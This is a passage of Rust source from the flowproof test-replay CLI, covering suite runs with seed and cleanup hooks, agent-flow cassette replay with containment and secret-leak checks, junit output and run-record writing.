    specs.sort_by(|a, b| rank(a).cmp(&rank(b)).then_with(|| a.cmp(b)));
}

/// Run a suite hook via `sh -c`, with the current spec path in
/// `FLOWPROOF_SPEC`. A non-zero exit aborts the suite: seed/cleanup that
/// silently failed is exactly the fragility the eval warned about.
fn run_hook(command: &str, spec_path: &Path, phase: &str) -> Result<(), String> {
    guard_suite_exec(
        phase,
        command,
        &format!("the suite.yaml governing {}", spec_path.display()),
    )?;
    // The hook's stdout goes to our stderr: our stdout is `--json`'s
    // report, and one `echo` from a hook in front of it made the output
    // unparseable for every caller (the desktop app, `flowproof mcp`, CI).
    // Still visible, like `env_from`'s stderr.
    let status = std::process::Command::new("sh")
        .arg("-c")
        .arg(command)
        .env("FLOWPROOF_SPEC", spec_path)
        .stdout(std::process::Stdio::from(std::io::stderr()))
        .status()
        .map_err(|e| format!("{phase} hook failed to start: {e}"))?;
    if !status.success() {
        return Err(format!(
            "{phase} hook exited with {} for {}",
            status.code().unwrap_or(-1),
            spec_path.display()
        ));
    }
    Ok(())
}

/// What a suite run does with a spec whose trace was never recorded.
/// Adoption reality: a suite's specs land in review before their traces do
/// (37/38 in the first external consumer) — one traceless spec must not
/// hard-fail everyone by default.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum MissingTrace {
    /// Report the flow as junit `skipped` with a reason (default).
    #[default]
    Skip,
    /// Record the missing trace first, then replay (`--record-missing`).
    Record,
    /// Hard error, pre-0.2.2 behavior (`--strict`).
    Error,
}

/// Record a spec in place (suite env already applied by the caller).
/// The core of `cmd_record` without its CLI rendering.
fn record_one(
    spec_path: &Path,
    out: &Path,
    manifest: &flowproof_agent::SuiteManifest,
    author: AuthorArg,
    recording: flowproof_driver::RecordingOptions,
) -> Result<flowproof_agent::RecordSummary, String> {
    let mut spec = FlowSpec::load(spec_path).map_err(|e| e.to_string())?;
    if spec.browser.is_none() {
        spec.browser = manifest.browser.clone();
    }
    // A directory run is a suite context, so a `session: <name>` resolves
    // against the manifest's identities (empty if none declared).
    spec.dereference_session(&manifest.identities, true)?;
    let fallback = author == AuthorArg::Auto
        && spec.has_plain_steps()
        && matches!(
            flowproof_agent::ConfiguredModel::from_env_result(),
            Ok(None)
        );
    let mut driver = record_driver(&spec)?;
    flowproof_agent::record_with_author_and_options(
        &spec,
        &mut driver,
        out,
        author.into(),
        recording,
    )
    .map_err(|e| {
        if fallback {
            format!(
                "no authoring model is configured; plain steps may use deterministic grammar fallback: {e}"
            )
        } else {
            e.to_string()
        }
    })
}

/// Run every recorded flow under `dir` as one suite: per-flow bundles as
/// usual, plus a merged `junit.xml` for CI, and a non-zero exit if ANY flow
/// fails. A failing flow does not stop the suite.
/// Record one flow as ERRORED and keep the suite going. A driver fault, an
/// unreadable trace or a failing seed hook is one flow's problem: before
/// this existed, the first such fault aborted the whole run and no merged
/// junit was written at all, so CI saw nothing (field report, round 3).
fn errored_flow(
    spec_path: &Path,
    name: &str,
    message: String,
    json: bool,
    flows: &mut Vec<serde_json::Value>,
    reports: &mut Vec<flowproof_replay::RunReport>,
) {
    let report = flowproof_replay::RunReport::errored(name, &message);
    if !json {
        println!("[ERROR] {name} ({message})");
    }
    flows.push(serde_json::json!({
        "spec": spec_path,
        "report": report,
        "report_path": null,
    }));
    reports.push(report);
}

/// Replay one agent flow inside a suite run, with the suite's hooks.
///
/// `Err` is a HARNESS fault (a failing seed or cleanup hook); the agent's own
/// verdict comes back as the inner `Result`, so a failing flow is a failing
/// flow rather than a broken suite. Cleanup runs whichever way replay went,
/// matching the ordering the step-replay path uses below.
fn run_agent_flow_in_suite(
    spec_path: &Path,
    spec: &FlowSpec,
    trace_path: &Path,
    manifest: &flowproof_agent::SuiteManifest,
    json: bool,
) -> Result<Result<(), String>, String> {
    if let Some(cmd) = &manifest.before_each {
        run_hook(cmd, spec_path, "before_each")?;
    }
    // The containment tier prints on every agent run, pass or fail - the
    // single-spec path does the same, and a suite must not hide it.
    let predicted = agent_flow::containment(spec);
    if !json {
        println!("{}", predicted.report_line());
    }
    let (tier, outcome) = agent_flow::replay(spec, trace_path);
    if !json && tier != predicted {
        println!("{}", tier.report_line());
    }
    if let Some(cmd) = &manifest.after_each {
        run_hook(cmd, spec_path, "after_each")?;
    }
    Ok(outcome)
}

pub fn run_suite(dir: &Path, json: bool, retries: u8, missing: MissingTrace) -> Result<u8, String> {
    run_suite_with_author(
        dir,
        RunOptions {
            trace: None,
            json,
            retries,
            from: None,
            until: None,
            missing,
            author: AuthorArg::Auto,
            values: ValuesArgs::default(),
            recording: flowproof_driver::RecordingOptions::default(),
            recovery: suite_checkpoint::RecoveryArgs::default(),
        },
    )
}

fn run_suite_with_author(dir: &Path, options: RunOptions) -> Result<u8, String> {
    let RunOptions {
        trace,
        json,
        retries,
        missing,
        author,
        values,
        recording,
        recovery,
        ..
    } = options;
    // Same fill-gaps-only seed `apply_suite_context` does for a single flow
    // (plans/001-credential-config.md, "How it reaches the flow") — this is
    // the other entry point that reaches a driver, and it built its own
    // manifest handling below without ever going through that chokepoint, so
    // the config file was invisible to every suite-mode `run`.
    config::seed_env();
    let mut specs = Vec::new();
    discover_specs(dir, &mut specs)?;
    if specs.is_empty() {
        return Err(format!("no *.flow.yaml specs under {}", dir.display()));
    }

    // An optional suite.yaml declares shared env and per-flow seed/cleanup
    // hooks — the sequencing a hand-written harness otherwise provides.
    let manifest = flowproof_agent::SuiteManifest::load_from_dir(dir)
        .map_err(|e| e.to_string())?
        .unwrap_or_default();
    manifest.check_min_version(env!("CARGO_PKG_VERSION"))?;
    order_specs(&mut specs, dir, &manifest.order);
    suite::select_specs(&mut specs, dir, &manifest)?;
    suite_checkpoint::validate_mode(&recovery, &manifest, retries, missing, trace.as_deref())?;
    apply_env_from(&manifest, dir)?;
    apply_suite_env(&manifest);

    // Control-id uniqueness is a suite-level property, enforced at load: two
    // flows sharing a control id would corrupt the audit coverage map. Only
    // parseable specs are considered here; a spec that will not parse is
    // reported as one broken flow in the loop below.
    let loaded: Vec<(String, FlowSpec)> = specs
        .iter()
        .filter_map(|p| FlowSpec::load(p).ok().map(|s| (p.display().to_string(), s)))
        .collect();
    flowproof_agent::check_control_ids(loaded.iter().map(|(p, s)| (p.as_str(), s)))?;

    let mut reports: Vec<flowproof_replay::RunReport> = Vec::new();
    let mut flows = Vec::new();
    let mut checkpoint =
        suite_checkpoint::Checkpoint::open(dir, &specs, &manifest, &values, &recovery)?;
    let mut blocked = 0usize;
    let mut paused = false;
    for spec_path in &specs {
        if let Some(checkpoint) = checkpoint.as_ref() {
            if let Some(report) = checkpoint.completed(spec_path) {
                if !json {
                    println!(
                        "[RESUMED] {} (previously confirmed; not executed)",
                        report.name
                    );
                }
                flows.push(serde_json::json!({"spec": spec_path, "report": report, "report_path": null, "resumed": true}));
                reports.push(report.clone());
                checkpoint.restore_exports(spec_path);
                continue;
            }
        }
        if paused {
            blocked += 1;
            let report = flowproof_replay::RunReport::skipped(
                &spec_path.display().to_string(),
                "paused at the requested checkpoint boundary",
            );
            flows.push(
                serde_json::json!({"spec": spec_path, "report": report, "report_path": null}),
            );
            reports.push(report);
            continue;
        }
        if let Some(reason) = suite::blocked_reason(spec_path, dir, &manifest, &specs, &reports) {
            blocked += 1;
            let report =
                flowproof_replay::RunReport::skipped(&spec_path.display().to_string(), &reason);
            if !json {
                println!("[SKIP] {} ({reason})", report.name);
            }
            flows.push(
                serde_json::json!({"spec": spec_path, "report": report, "report_path": null}),
            );
            reports.push(report);
            continue;
        }
        let mut authoring = None;
        // The env-flag gate wins over everything (including --strict's
        // missing-trace error): a deliberately gated flow with no trace
        // is a skip, not a failure. Loading here also surfaces spec parse
        // errors for every suite member.
        let gated_spec = match FlowSpec::load(spec_path).map_err(|e| e.to_string()) {
            Ok(spec) => spec,
            // A spec that will not parse is one broken flow, not a broken
            // suite: record it and keep going.
            Err(e) => {
                errored_flow(
                    spec_path,
                    &spec_path.display().to_string(),
                    e,
                    json,
                    &mut flows,
                    &mut reports,
                );
                continue;
            }
        };
        let values_overlay = match apply_values_context(spec_path, &values) {
            Ok(overlay) => overlay,
            Err(e) => {
                errored_flow(
                    spec_path,
                    &gated_spec.name,
                    e,
                    json,
                    &mut flows,
                    &mut reports,
                );
                continue;
            }
        };
        if let Some(reason) = gated_spec.skip_reason() {
            let report = flowproof_replay::RunReport::skipped(&gated_spec.name, &reason);
            if !json {
                println!("[SKIP] {} ({reason})", report.name);
            }
            flows.push(serde_json::json!({
                "spec": spec_path,
                "report": report,
                "report_path": null,
            }));
            reports.push(report);
            continue;
        }
        let trace_path = default_trace_path(spec_path);
        if !trace_path.exists() {
            match missing {
                MissingTrace::Error => {
                    errored_flow(
                        spec_path,
                        &gated_spec.name,
                        format!(
                            "trace {} not found — run `flowproof record {}` first",
                            trace_path.display(),
                            spec_path.display()
                        ),
                        json,
                        &mut flows,
                        &mut reports,
                    );
                    continue;
                }
                MissingTrace::Record => {
                    if !json {
                        println!("[RECORD] {} (no trace yet)", spec_path.display());
                    }
                    match record_one(spec_path, &trace_path, &manifest, author, recording) {
                        Ok(summary) => {
                            if !json {
                                for decision in &summary.routing {
                                    println!(
                                        "  [AUTHOR {}] {}: {}",
                                        decision.route, decision.step, decision.intent
                                    );
                                    if let Some(warning) = &decision.warning {
                                        eprintln!("WARNING: step {}: {warning}", decision.step);
                                    }
                                }
                            }
                            authoring = Some(summary);
                        }
                        Err(e) => {
                            errored_flow(
                                spec_path,
                                &gated_spec.name,
                                e,
                                json,
                                &mut flows,
                                &mut reports,
                            );
                            continue;
                        }
                    }
                    // Fall through to the normal replay below.
                }
                MissingTrace::Skip => {
                    // The flow never ran: no hooks, no run bundle — just a
                    // visible skipped entry so coverage doesn't silently
                    // shrink.
                    let reason = format!(
                        "no trace recorded — flowproof record {}",
                        spec_path.display()
                    );
                    let report = flowproof_replay::RunReport::skipped(&gated_spec.name, &reason);
                    if !json {
                        println!("[SKIP] {} ({reason})", report.name);
                    }
                    flows.push(serde_json::json!({
                        "spec": spec_path,
                        "report": report,
                        "report_path": null,
                        "authoring": authoring,
                    }));
                    reports.push(report);
                    continue;
                }
            }
        }
        if let Some(checkpoint) = checkpoint.as_mut() {
            checkpoint.begin(spec_path)?;
        }
        // Agent flows replay their CASSETTE, not the step trace, exactly as
        // the single-spec path at `run_one` does.
        //
        // Without this branch the suite fell through to `load_trace` below,
        // which parses a UI trace one JSON object per line. An agent cassette
        // is a single `{app, mocks, cassette}` document, so every agent flow
        // in a directory run errored with "invalid trace line" - traces that
        // `flowproof record` had just written, and that `flowproof run <spec>`
        // replayed fine one at a time. Directory mode is what a suite and CI
        // invoke, so agent flows were effectively unrunnable there.
        if gated_spec.app.id() == "agent" {
            let started = Instant::now();
            match run_agent_flow_in_suite(spec_path, &gated_spec, &trace_path, &manifest, json) {
                Ok(outcome) => {
                    let report = flowproof_replay::RunReport::agent(
                        &gated_spec.name,
                        outcome.as_ref().err().map(String::as_str),
                        started.elapsed().as_millis() as u64,
                    );
                    if !json {
                        match &outcome {
                            Ok(()) => {
                                println!("[PASS] {} ({} ms)", report.name, report.duration_ms)
                            }
                            Err(why) => println!("[FAIL] {} — {why}", report.name),
                        }
                    }
                    // Agent flows produce no run bundle, so there is no
                    // per-flow result path - the suite record below still
                    // carries the verdict.
                    flows.push(serde_json::json!({
                        "spec": spec_path,
                        "report": report,
                        "report_path": null,
                    }));
                    reports.push(report);
                }
                // A hook fault is a harness fault, not a verdict about the
                // agent: same treatment every other flow's hook failure gets.
                Err(e) => {
                    errored_flow(
                        spec_path,
                        &gated_spec.name,
                        e,
                        json,
                        &mut flows,
                        &mut reports,
                    );
                }
            }
            continue;
        }
        // Seed before the flow; a failing hook fails the flow, not the run.
        if let Some(cmd) = &manifest.before_each {
            if let Err(e) = run_hook(cmd, spec_path, "before_each") {
                errored_flow(
                    spec_path,
                    &gated_spec.name,
                    e,
                    json,
                    &mut flows,
                    &mut reports,
                );
                continue;
            }
        }
        // The secret-leak scan is spec-driven (the trace stores no secret-leak
        // steps): replay re-observes the corpus and scans the same names.
        let secret_scan = flowproof_replay::SecretScan {
            assertions: gated_spec.secret_leak_assertions(),
        };
        let replayed = flowproof_replay::load_trace(&trace_path)
            .map_err(|e| e.to_string())
            // A fresh driver per flow: full isolation, like Playwright
            // contexts. A driver fault here ends THIS flow only.
            .and_then(|(header, _)| {
                replay_with_retries(
                    &trace_path,
                    &header,
                    retries,
                    if json {
                        ReplayOutput::Quiet
                    } else {
                        ReplayOutput::Human
                    },
                    &secret_scan,
                    recording,
                    &gated_spec.exports,
                    &gated_spec,
                    None,
                )
            });
        // Cleanup always runs, pass, fail or error.
        let cleanup = match &manifest.after_each {
            Some(cmd) => run_hook(cmd, spec_path, "after_each"),
            None => Ok(()),
        };
        // Replay first, cleanup second, and only then decide the outcome:
        // whichever failed, the cleanup has already run.
        let (report, run_dir, attempts, exported) =
            match replayed.and_then(|tuple| cleanup.map(|()| tuple)) {
                Ok(tuple) => tuple,
                Err(e) => {
                    errored_flow(
                        spec_path,
                        &gated_spec.name,
                        e,
                        json,
                        &mut flows,
                        &mut reports,
                    );
                    continue;
                }
            };
        let result_path = match report.write_into(&run_dir).map_err(|e| e.to_string()) {
            Ok(path) => path,
            Err(e) => {
                errored_flow(
                    spec_path,
                    &gated_spec.name,
                    e,
                    json,
                    &mut flows,
                    &mut reports,
                );
                continue;
            }
        };
        // A passing flow's exports become environment variables for the
        // flows that follow — how a value minted on one surface (an order
        // number off SAP's status bar) reaches a spec driving another (the
        // portal that must show it). Process-local, gone when the run ends.
        // The visible line names WHAT was exported, never what it held: a
        // captured value stays out of CI logs the same way it stays out of
        // the trace.
        if report.passed {
            if let Some(checkpoint) = checkpoint.as_mut() {
                checkpoint.complete(spec_path, &report, &exported)?;
                paused = recovery
                    .stop_after
                    .as_ref()
                    .is_some_and(|path| dir.join(path) == *spec_path);
            }
        }
        let export_names: Vec<&str> = exported.iter().map(|(n, _)| n.as_str()).collect();
        drop(values_overlay);
        if report.passed {
            for (name, value) in &exported {
                std::env::set_var(name, value);
            }
        }
        if !json {
            println!(
                "[{}] {} ({} ms){}{}",
                if report.passed { "PASS" } else { "FAIL" },
                report.name,
                report.duration_ms,
                if report.degraded { " DEGRADED" } else { "" },
                if attempts > 1 {
                    format!(" (after {attempts} attempts)")
                } else {
                    String::new()
                },
            );
            if report.passed && !export_names.is_empty() {
                println!("  [EXPORT] {}", export_names.join(", "));
            }
            if !report.passed {
                for step in report.steps.iter().filter(|s| s.detail.is_some()) {
                    println!(
                        "    [FAIL] {} {} — {}",
                        step.id,
                        step.intent,
                        step.detail.as_deref().unwrap_or("")
                    );
                }
            }
        }
        flows.push(serde_json::json!({
            "spec": spec_path,
            "report": report,
            "report_path": result_path,
            "authoring": authoring,
            // Names only, by the same rule as the [EXPORT] line.
            "exports": export_names,
        }));
        reports.push(report);
    }

    let junit_path = dir.join(".flowproof").join("suite-junit.xml");
    std::fs::create_dir_all(junit_path.parent().expect("suite dir has a parent"))
        .map_err(|e| e.to_string())?;
    std::fs::write(
        &junit_path,
        flowproof_replay::RunReport::suite_junit_xml(reports.iter()),
    )
    .map_err(|e| e.to_string())?;

    // The structured run record: every flow, folded with its control verdict,
    // read from the reports just produced (no re-replay). `flows` and `reports`
    // are pushed in lockstep, so they align 1:1; each flow's spec is looked up
    // for its `control:` block (a spec that would not parse has no control).
    let spec_by_path: std::collections::HashMap<&str, &FlowSpec> =
        loaded.iter().map(|(p, s)| (p.as_str(), s)).collect();
    let flow_records: Vec<flowproof_replay::FlowRecord> = flows
        .iter()
        .zip(&reports)
        // Resumed stages are historical evidence. Re-dating their passing
        // control verdicts would manufacture a fresh successful audit read.
        .filter(|(entry, _)| entry.get("resumed") != Some(&serde_json::Value::Bool(true)))
        .map(|(entry, report)| {
            let spec_path = entry
                .get("spec")
                .and_then(|v| v.as_str())
                .map(PathBuf::from)
                .unwrap_or_default();
            let spec = spec_by_path
                .get(spec_path.to_string_lossy().as_ref())
                .copied();
            flow_record_from_report(&spec_path, dir, spec, report)
        })
        .collect();
    if !flow_records.is_empty() {
        write_run_record(dir, flow_records);
    }

    let skipped = reports.iter().filter(|r| r.trace_id == "skipped").count();
    let errored = reports.iter().filter(|r| r.trace_id == "errored").count();
    let passed = reports.iter().filter(|r| r.passed).count() - skipped;
    let ran = reports.len() - skipped;
    let all_passed = blocked == 0 && reports.iter().all(|r| r.passed);
    if json {
        let payload = serde_json::json!({
            "flows": flows,
            "passed": all_passed,
            "skipped": skipped,
            "blocked": blocked,
            "errored": errored,
            "junit_path": junit_path,
        });
        println!(
            "{}",
            serde_json::to_string_pretty(&payload).map_err(|e| e.to_string())?
        );
    } else {
        println!(
            "{}: {passed}/{ran} flows passed{}{} -> {}",
            if all_passed { "PASS" } else { "FAIL" },
            if skipped > 0 {
                format!(", {skipped} skipped")
            } else {
                String::new()
            },
            if errored > 0 {
                format!(", {errored} errored")
            } else {
                String::new()
            },
            junit_path.display()
        );
        if reports.iter().any(|r| r.degraded) {
            println!("DEGRADED: fallback selectors were needed in some flows — heal them");
        }
    }
    Ok(if errored > 0 {
        EXIT_ERROR
    } else if all_passed {
        EXIT_PASS
    } else {
        EXIT_FAIL
    })
}

/// How many run records to keep under a suite's `.flowproof/runs/`. Older
/// records are pruned after each new one, so the history stays bounded while
/// leaving a `--since` window to diff against.
const RUN_RECORD_RETENTION: usize = 10;

/// Mint a run-id and its RFC3339 start stamp. The run-id leads with a
/// filesystem-safe RFC3339 timestamp (colons rewritten to dashes) so a plain
/// string sort is chronological, and ends with a short suffix that
/// disambiguates same-second runs. The real clock is fine here: the record is
/// an OUTPUT artifact, not a trace input, so it never touches replay
/// determinism.
fn mint_run_id() -> (String, String) {
    let now = chrono::Utc::now();
    let started_at = now.to_rfc3339_opts(chrono::SecondsFormat::Secs, true);
    let stamp = now.format("%Y-%m-%dT%H-%M-%SZ");
    // A cheap, dependency-free suffix: the pid mixed with the sub-second
    // nanos. It only needs to break ties between runs in the same second.
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos())
        .unwrap_or(0);
    let suffix = (std::process::id() ^ nanos) & 0xffff;
    (format!("{stamp}-{suffix:04x}"), started_at)
}

/// A path relative to the suite directory, for the record's stable, portable
/// references (the flow path, the evidence trace pointer).
fn rel(dir: &Path, path: &Path) -> String {
    path.strip_prefix(dir).unwrap_or(path).display().to_string()
}

/// The suite directory containing a single spec, for a single-spec run's
/// record. `.` when the spec has no parent component.
fn spec_dir(spec_path: &Path) -> PathBuf {
    spec_path
        .parent()
        .filter(|p| !p.as_os_str().is_empty())
        .map(Path::to_path_buf)
        .unwrap_or_else(|| PathBuf::from("."))
}

/// Build a flow's `control:` row for the run record from a control verdict
/// already read (from the flow's replay report or an agent flow's outcome).
/// Returns `None` for a flow with no `control:` block. Everything else - the
/// lanes, the secret names, the corpus/exclusion descriptors, the evidence
/// pointers - comes from the spec, never a resolved value.
fn build_control_record(
    spec_path: &Path,
    dir: &Path,
    spec: &FlowSpec,
    verdict: flowproof_replay::ControlVerdict,
    reason: Option<String>,
    // The tier the run ACHIEVED, where a run decided one. `None` for a flow
    // that never ran an agent - a step-engine flow has no agent run to ask.
    achieved: Option<&flowproof_adapters::Containment>,
) -> Option<flowproof_replay::ControlRecord> {
    let control = spec.control.as_ref()?;
    let secrets_checked = spec.secret_leak_selectors();
    // The corpus + exclusions describe ONLY a flow that actually ran a
    // secret-leak scan, exactly as the live audit renderer always has.
    let (corpus, excluded) = if secrets_checked.is_empty() {
        (Vec::new(), Vec::new())
    } else {
        secret_scan_corpus_report(spec.app.id())
    };
    let mut lanes = Vec::new();
    if agent_flow::engages_egress(spec) {
        lanes.push("egress".to_string());
    }
    if spec
        .steps
        .iter()
        .any(|s| matches!(s, flowproof_agent::SpecStep::AssertNoSideEffect { .. }))
    {
        lanes.push("side_effects".to_string());
    }
    if !secrets_checked.is_empty() {
        lanes.push("secret_leak".to_string());
    }
    let trace_path = default_trace_path(spec_path);
    // The containment tier THIS host actually ran under. A flow that engages
    // no egress claims no tier, so the field stays absent rather than
    // recording a "not contained" that was never in question.
    //
    // The RUN's answer where it decided one, and only the probe's prediction
    // where it did not. This field is read twice: once as the record's own
    // containment line, and once below to decide whether the blocked lane is
    // evidence at all. So a predicted "not contained" over a run that WAS
    // contained does not merely mislabel the record - it discards the
    // destinations that run actually refused.
    let containment = agent_flow::engages_egress(spec)
        .then(|| {
            achieved
                .cloned()
                .unwrap_or_else(|| agent_flow::containment(spec))
        })
        .filter(|_| spec.app.id() == "agent");
    // The egress blocked lane is an agent-flow concept; it is a value-free
    // audit descriptor, safe to read off any agent trace.
    //
    // It is read from the RECORDED trace, so it is only evidence about THIS
    // run when this run was itself contained. A Linux recording replayed on
    // a host without containment would otherwise present destinations some
    // other machine blocked, on some other day, as proof for an uncontained
    // run - the record's most misleading possible sentence.
    let blocked = match (spec.app.id(), &containment) {
        ("agent", Some(tier)) if tier.is_enforced() => agent_flow::egress_blocked(&trace_path),
        _ => Vec::new(),
    };
    Some(flowproof_replay::ControlRecord {
        id: control.id.clone(),
        title: control.title.clone(),
        verdict,
        reason,
        lanes,
        containment: containment.as_ref().map(agent_flow::containment_tag),
        evidence: flowproof_replay::Evidence {
            trace: rel(dir, &trace_path),
            blocked,
        },
        secrets_checked,
        corpus,
        excluded,
    })
}

/// Fold one flow's replay report into its record row, reading the control
/// verdict from the report (never re-replaying). `spec` is `None` for a flow
/// whose spec would not parse.
fn flow_record_from_report(
    spec_path: &Path,
    dir: &Path,
    spec: Option<&FlowSpec>,
    report: &flowproof_replay::RunReport,
) -> flowproof_replay::FlowRecord {
    let control = match spec {
        Some(spec) if spec.control.is_some() => {
            let (verdict, reason) = flowproof_replay::ControlVerdict::from_run_report(report);
            build_control_record(spec_path, dir, spec, verdict, reason, None)
        }
        _ => None,
    };
    flowproof_replay::FlowRecord {
        flow: rel(dir, spec_path),
        status: flowproof_replay::FlowStatus::from_run_report(report),
        degraded: report.degraded,
        control,
    }
}

/// Write a run record under `dir/.flowproof/runs/<run-id>/report.json`, then
/// prune the history to the most recent [`RUN_RECORD_RETENTION`]. Best-effort:
/// the record is an output, so a write failure warns but never changes the
/// run's exit code. Pruning is logged, never silent.
fn write_run_record(dir: &Path, flows: Vec<flowproof_replay::FlowRecord>) {
    let (run_id, started_at) = mint_run_id();
    let record = flowproof_replay::RunRecord {
        run_id,
        started_at,
        flowproof_version: env!("CARGO_PKG_VERSION").to_string(),
        env: flowproof_replay::RunEnv::current(),
        flows,
    };
    match record.write(dir, RUN_RECORD_RETENTION) {
        Ok((path, pruned)) => {
            eprintln!("wrote run record -> {}", path.display());
            if !pruned.is_empty() {
                eprintln!(
                    "pruned {} old run record(s), keeping the most recent \
                     {RUN_RECORD_RETENTION}: {}",
                    pruned.len(),
                    pruned.join(", ")
                );
            }
        }
        Err(e) => eprintln!(
            "warning: could not write run record under {}: {e}",
            dir.display()
        ),
    }
}

struct RunOptions {
    trace: Option<PathBuf>,
    json: bool,
    retries: u8,
    /// `--from`/`--until`: replay part of one flow.
    from: Option<u32>,
    until: Option<u32>,
    missing: MissingTrace,
    author: AuthorArg,
    values: ValuesArgs,
    recording: flowproof_driver::RecordingOptions,
    recovery: suite_checkpoint::RecoveryArgs,
}

fn cmd_run(spec_path: &Path, options: RunOptions) -> Result<u8, String> {
    if spec_path.is_dir() {
        return run_suite_with_author(spec_path, options);
    }
    let RunOptions {
        trace,
        json,
        retries,
        from,
        until,
        values,
        recording,
        recovery,
        ..
    } = options;
    let partial = from.is_some() || until.is_some();
    if recovery.checkpoint.is_some() || recovery.resume || recovery.stop_after.is_some() {
        return Err("checkpoint options require a suite directory".into());
    }
    // A single flow gets its suite's env/data too — replay resolves ${VAR}
    // at moment-of-use, so the same values must be present as at record.
    // And its HOOKS: running one spec to debug it has to put the app in
    // the same state the suite would, or the spec fails for a reason that
    // has nothing to do with the spec. A field run found this the
    // expensive way - the second consecutive single-spec run failed on
    // state the first had left behind, while the suite passed.
    let manifest = apply_suite_context(spec_path)?;
    let _values = apply_values_context(spec_path, &values)?;
    // Load the spec for its gate (this also surfaces spec parse errors on
    // single runs, deliberately — a typo'd spec should not replay).
    let mut spec = FlowSpec::load(spec_path).map_err(|e| e.to_string())?;
    // Surface a bad `session: <name>` the same way record would: a bare name
    // with no governing suite is a load-time error naming the missing suite.
    dereference_identity(&mut spec, manifest.as_ref())?;
    if let Some(reason) = spec.skip_reason() {
        let report = flowproof_replay::RunReport::skipped(&spec.name, &reason);
        // A skip is still a run: record it, so audit sees the flow's control
        // as a capability-error (it never ran) rather than nothing at all.
        let dir = spec_dir(spec_path);
        let flow = flow_record_from_report(spec_path, &dir, Some(&spec), &report);
        write_run_record(&dir, vec![flow]);
        if json {
            let payload = serde_json::json!({
                "report": report,
                "report_path": null,
                "skipped": reason,
            });
            println!(
                "{}",
                serde_json::to_string_pretty(&payload).map_err(|e| e.to_string())?
            );
        } else {
            println!("[SKIP] {} ({reason})", report.name);
        }
        return Ok(EXIT_PASS);
    }
    let trace_path = trace.unwrap_or_else(|| default_trace_path(spec_path));
    if partial && spec.app.id() == "agent" {
        return Err("an agent flow replays its cassette whole; --from/--until do not apply".into());
    }
    if partial
        && std::fs::read_to_string(spec_path)
            .is_ok_and(|yaml| flowproof_agent::spec::uses_foreach(&yaml))
    {
        return Err("a flow that uses `foreach:` cannot be run in part yet; run it whole".into());
    }

    // Agent flows replay their cassette through the model-boundary proxy,
    // not the step-replay engine. Suite hooks still apply - the same
    // before/after contract every single-spec run gets.
    if spec.app.id() == "agent" {
        if !trace_path.exists() {
            return Err(format!(
                "trace {} not found — run `flowproof record {}` first",
                trace_path.display(),
                spec_path.display()
            ));
        }
        if let Some(cmd) = manifest.as_ref().and_then(|m| m.before_each.as_ref()) {
            run_hook(cmd, spec_path, "before_each")?;
        }
        // The containment tier prints on EVERY agent run, pass or fail.
        let predicted = agent_flow::containment(&spec);
        if !json {
            println!("{}", predicted.report_line());
        }
        let (tier, outcome) = agent_flow::replay(&spec, &trace_path);
        if !json && tier != predicted {
            println!("{}", tier.report_line());
        }
        if let Some(cmd) = manifest.as_ref().and_then(|m| m.after_each.as_ref()) {
            run_hook(cmd, spec_path, "after_each")?;
        }
        // Fold this agent flow into a run record before reporting. Agent flows
        // never reach the step engine, so the verdict is read from the replay
        // OUTCOME rather than a step report.
        let dir = spec_dir(spec_path);
        let (verdict, reason) = flowproof_replay::ControlVerdict::from_outcome(&outcome);
        let control = if spec.control.is_some() {
            build_control_record(spec_path, &dir, &spec, verdict, reason, Some(&tier))
        } else {
            None
        };
        let flow = flowproof_replay::FlowRecord {
            flow: rel(&dir, spec_path),
            status: if outcome.is_ok() {
                flowproof_replay::FlowStatus::Pass
            } else {
                flowproof_replay::FlowStatus::Fail
            },
            degraded: false,
            control,
        };
        write_run_record(&dir, vec![flow]);
        return match outcome {
            Ok(()) => {
                if json {
                    println!(
                        "{}",
                        serde_json::json!({
                            "passed": true,
                            "app": "agent",
                            "containment": tier.report_line(),
                            "contained": tier.is_enforced(),
                        })
                    );
                } else {
                    println!("PASS: {}", spec.name);
                }
                Ok(EXIT_PASS)
            }
            Err(why) => {
                if json {
                    println!(
                        "{}",
                        serde_json::json!({
                            "passed": false,
                            "app": "agent",
                            "error": why,
                            "containment": tier.report_line(),
                            "contained": tier.is_enforced(),
                        })
                    );
                } else {
                    println!("FAIL: {} — {why}", spec.name);
                }
                Ok(EXIT_FAIL)
            }
        };
    }

    if !trace_path.exists() {
        return Err(format!(
            "trace {} not found — run `flowproof record {}` first",
            trace_path.display(),
            spec_path.display()
        ));
    }
    // Peek the header to pick the right driver for the recorded app.
    let (header, trace_steps) =
        flowproof_replay::load_trace(&trace_path).map_err(|e| e.to_string())?;
    // A kept browser is a web flow's: other apps already stay open after a
    // run, and a multi-surface flow's browser is one of several.
    if kept_browser_requested() {
        if !header.apps.is_empty() {
            return Err(
                "--leave-open/--attach keep a single web flow's browser, not a multi-surface \
                 flow's"
                    .into(),
            );
        }
        if header.app.name != "web" && !json {
            eprintln!(
                "note: --leave-open/--attach only change web flows; {} is left as it is \
                 after every run",
                header.app.name
            );
        }
    }
    // A partial run is refused BEFORE anything touches the app: a range the
    // flow does not have, or a selected step that reads a capture only an
    // unselected one makes.
    let selection = if partial {
        let (range, steps) = flowproof_agent::selection::select(&spec, &trace_steps, from, until)?;
        Some(flowproof_replay::TraceSelection {
            range: flowproof_replay::Selection {
                from: range.from,
                until: range.until,
            },
            steps,
        })
    } else {
        None
    };
    // Seed before the flow, exactly as `run_suite` does.
    if let Some(cmd) = manifest.as_ref().and_then(|m| m.before_each.as_ref()) {
        run_hook(cmd, spec_path, "before_each")?;
    }
    // The secret-leak scan is driven by the SPEC (the trace stores no
    // secret-leak steps; the feature is additive): replay re-observes the
    // corpus and scans the same names as record.
    let secret_scan = flowproof_replay::SecretScan {
        assertions: spec.secret_leak_assertions(),
    };
    // Exports resolve here too — a single run has no downstream flow to
    // hand them to, but the VERDICT must not depend on suite vs single
    // invocation: an export that cannot resolve fails the flow either way.
    let replayed = replay_with_retries(
        &trace_path,
        &header,
        retries,
        if json {
            ReplayOutput::Json
        } else {
            ReplayOutput::Human
        },
        &secret_scan,
        recording,
        &spec.exports,
        &spec,
        selection.as_ref(),
    );
    // Cleanup always runs, pass, fail or error - the suite's rule, and the
    // reason it exists is that a flow which errors is exactly when a left
    // -behind fixture hurts most.
    let cleanup = match manifest.as_ref().and_then(|m| m.after_each.as_ref()) {
        Some(cmd) => run_hook(cmd, spec_path, "after_each"),
        None => Ok(()),
    };
    let (report, run_dir, _attempts, _exported) = replayed?;
